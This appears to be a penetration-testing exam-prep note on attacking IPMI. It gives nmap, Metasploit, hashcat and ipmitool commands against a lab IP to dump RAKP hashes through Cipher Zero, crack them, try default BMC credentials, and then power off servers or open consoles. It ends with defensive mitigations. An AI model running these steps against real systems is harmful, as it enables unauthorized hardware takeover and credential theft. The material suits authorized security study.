# 06 — IPMI Enumeration & Attacks
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 623/UDP is open.
>
> **FLOW:** VERSION CHECK → CIPHER ZERO TEST → HASH DUMP → CRACK → BMC ACCESS
>
> **PRIMARY CHECKS:** `nmap ipmi-cipher-zero`, `msf ipmi_dumphashes`, `hashcat -m 7300`
>
> **GOAL:** Extract password hashes via RAKP vulnerability (Cipher Zero) or use default credentials to gain hardware-level control (Power On/Off, Console Access).

---

## 🎯 OBJECTIVE

Exploit weak authentication in IPMI 2.0 (RAKP protocol) to retrieve password hashes without valid credentials, or leverage default credentials to manage the server's Baseboard Management Controller (BMC) independently of the OS.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Script Scan
nmap -sU -p 623 --script ipmi-version,ipmi-cipher-zero 172.16.5.25 -oA ipmi_enum

# Metasploit Version Scan
use auxiliary/scanner/ipmi/ipmi_version
set RHOSTS 172.16.5.25
run
```

## Manual

### Banner/Version Check

```bash
# Check if port is responsive
nc -nvu 172.16.5.25 623
```

> [!CHECK]  
> **Look for:**
> - `IPMI-2.0` support.
> - `Cipher Zero` vulnerability (Critical).
> - Default credentials (`admin:admin`, `root:calvin`).

---

# 🧭 02 — DECISION TREE

```text
                     IPMI PORT OPEN
                          │
                          ▼
                 Cipher Zero Vuln?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Dump Hashes     Try Default Creds
              (Metasploit)    (ipmitool)
                    │           │
                    ▼           ▼
              Crack Hashes    Success?
              (Hashcat m7300)   │
                    │         YES
                    ▼           │
              Valid Creds     Access BMC
                    │           │
                   FAIL         ▼
                    │      Power/Console Control
                    ▼           │
              Try Brute Force   NO
              (Rare/Slow)       │
                                ▼
                          Move On
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Cipher Zero (RAKP Authentication Bypass)

> [!WHEN]  
> Target supports IPMI 2.0 and has "Cipher Zero" enabled (CVE-2013-4786). This allows unauthenticated hash retrieval.

### CHECK

```bash
nmap -sU -p 623 --script ipmi-cipher-zero 172.16.5.25
# Output: VULNERABLE: IPMI 2.0 RAKP Authentication Remote Password Hash Retrieval
```

### EXPLOIT

```bash
# Metasploit Module
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS 172.16.5.25
set OUTPUT_HASHCAT_FILE ipmi_hashes.txt
run
```

### VERIFY

Check `ipmi_hashes.txt` for extracted hashes.

---

## Attack Vector 2 — Hash Cracking

> [!WHEN]  
> Hashes obtained from Cipher Zero exploit.

### CHECK

```bash
cat ipmi_hashes.txt
# Format: user:uid:hash:salt:privilege_level
```

### EXPLOIT

```bash
# Hashcat Mode 7300 (IPMI2 RAKP HMAC-SHA1)
hashcat -m 7300 ipmi_hashes.txt /usr/share/wordlists/rockyou.txt
```

### NEXT

Use cracked credentials with **Vector 3**.

---

## Attack Vector 3 — BMC Access & Control

> [!WHEN]  
> Valid credentials obtained (via cracking or defaults).

### CHECK

```bash
# Test connection
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 chassis status
```

### EXPLOIT

```bash
# List Users
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 user list

# Power Control
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 power off
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 power reset

# Serial Over LAN (Console Access)
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 sol activate
```

> [!WARNING]  
> `power off` will shut down the server. Use `power status` first. `sol activate` gives you a console session even if the OS is down.

---

## Attack Vector 4 — Default Credentials

> [!WHEN]  
> Cipher Zero is patched or disabled.

### EXPLOIT

```bash
# Common Defaults
# admin:admin
# root:calvin
# ADMIN:ADMIN
# user:user

ipmitool -I lanplus -H 172.16.5.25 -U admin -P admin chassis status
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify access level
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 user summary

# Verify power state
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 power status
```

> [!SUCCESS]  
> You have hardware-level control over the target server.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Do not leave backdoor users. Restore power state if changed.

```bash
# Remove backdoor user (if created)
ipmitool -I lanplus -H 172.16.5.25 -U forend -P Klmcargo2 user disable <ID>
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
IPMI ATTACKS
│
├── Check Version (ipmi-version)
├── Test Cipher Zero (ipmi-cipher-zero)
├── Dump Hashes (ipmi_dumphashes)
├── Crack Hashes (Hashcat m7300)
└── Access BMC (ipmitool) → Power/Console
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Version Scan|`nmap -sU -p 623 --script ipmi-version 172.16.5.25`|
|Cipher Zero|`nmap -sU -p 623 --script ipmi-cipher-zero 172.16.5.25`|
|Dump Hashes|`msf > use auxiliary/scanner/ipmi/ipmi_dumphashes`|
|Crack Hash|`hashcat -m 7300 hashes.txt rockyou.txt`|
|Test Creds|`ipmitool -I lanplus -H 172.16.5.25 -U u -P p chassis status`|
|List Users|`ipmitool ... user list`|
|Power Off|`ipmitool ... power off`|
|Console|`ipmitool ... sol activate`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Cipher Zero|Unauthenticated hash requests|Disable Cipher Zero in BMC config|
|Default Creds|Login attempts from unknown IPs|Change default passwords immediately|
|Hash Cracking|N/A (Offline)|Use strong, complex passwords|
|Network Exposure|Traffic on Port 623 from WAN|Restrict IPMI to management VLAN|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **IPMI is out-of-band management.** It works even when the server is off. If you own IPMI, you own the hardware. Cipher Zero is the most critical misconfiguration, allowing hash extraction without any prior access.

> [!TLDR]  
> **1. Check Cipher Zero → 2. Dump Hashes → 3. Crack (m7300) → 4. Login (ipmitool) → 5. Control Hardware.**

---

Next: **07_SMB**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

